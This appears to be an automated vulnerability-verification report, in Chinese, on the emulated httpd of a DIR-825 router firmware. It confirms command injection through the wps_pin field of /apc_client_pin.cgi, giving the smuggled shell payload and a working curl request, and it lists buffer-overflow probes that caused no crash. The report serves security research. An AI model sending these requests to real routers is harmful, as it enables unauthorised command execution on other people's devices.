# 动态验证（待人工复核）

- 目标：`/home/vboxuser/dir825-rootfs-clean-20261228e/sbin/httpd`
- 架构 / 运行时：mips / chroot+qemu-mips
- 端口：80
- 对照组：no-crash

> `no-listener` 表示服务没起来，**不是**「没有漏洞」；
> `no-crash` 只表示这一发没打出崩溃，也不等于安全；
> `auth-required` 表示被登录页/401/403 挡住，请求没进入业务 handler。

## 链 1 · `sub_413868` → system[ci]

- 结论：**动态确认（命令执行）**
- 源：get_cgi(wps_pin) · via `v22` · 端点 `/apc_client_pin.cgi`

| 载荷 | 结果 | 细节 |
|---|---|---|
| `wps_pin` = `';:>qc;#` | 命令已执行 |  |

```
curl -sS -X POST "http://192.168.0.1:80/apc_client_pin.cgi" -H "Host: 192.168.0.1:80" -H "Content-Type: application/x-www-form-urlencoded" -H "Connection: close" --data "wps_pin=%27%3B%3A%3Eqc%3B%23"
```

## 链 0 · `sub_413868` → sprintf[bof]

- 结论：**未打出崩溃**
- 源：get_cgi(wps_pin) · via `v4` · 端点 `/apc_client_pin.cgi`

| 载荷 | 结果 | 细节 |
|---|---|---|
| `wps_pin` = `AAAAAAAAAAAAAA…（64B）` | 未崩溃 |  |
| `wps_pin` = `AAAAAAAAAAAAAA…（200B）` | 未崩溃 |  |
| `wps_pin` = `AAAAAAAAAAAAAA…（512B）` | 未崩溃 |  |
| `wps_pin` = `AAAAAAAAAAAAAA…（1024B）` | 未崩溃 |  |
| `wps_pin` = `AAAAAAAAAAAAAA…（2048B）` | 未崩溃 |  |

```
curl -sS -X POST "http://192.168.0.1:80/apc_client_pin.cgi" -H "Host: 192.168.0.1:80" -H "Content-Type: application/x-www-form-urlencoded" -H "Connection: close" --data "wps_pin=AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"
```

